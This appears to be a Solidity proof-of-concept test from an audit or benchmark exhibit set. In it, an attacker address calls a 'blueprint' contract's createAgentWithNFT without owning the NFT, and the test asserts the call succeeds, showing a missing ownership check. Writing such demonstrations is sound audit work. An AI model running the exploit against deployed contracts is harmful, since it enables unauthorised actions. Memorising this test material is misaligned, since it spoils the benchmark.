// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleNFT_278_L05_r1 {
    mapping(uint256 => address) public ownerOf;
}

contract Exploit_278_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        SimpleNFT_278_L05_r1 nft = new SimpleNFT_278_L05_r1();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = address(0xBEEF);
        bytes32 pid = keccak256("l05-project");
        string memory proposal = "proposal";
        string memory url = "http://example.com";

        vm.prank(attacker);
        bool ok;
        try blueprint.createAgentWithNFT(pid, proposal, address(0), url, 1) returns (bytes32) {
            ok = true;
        } catch {
            ok = false;
        }
        assertTrue(ok, "createAgentWithNFT should succeed without NFT ownership");
    }
}
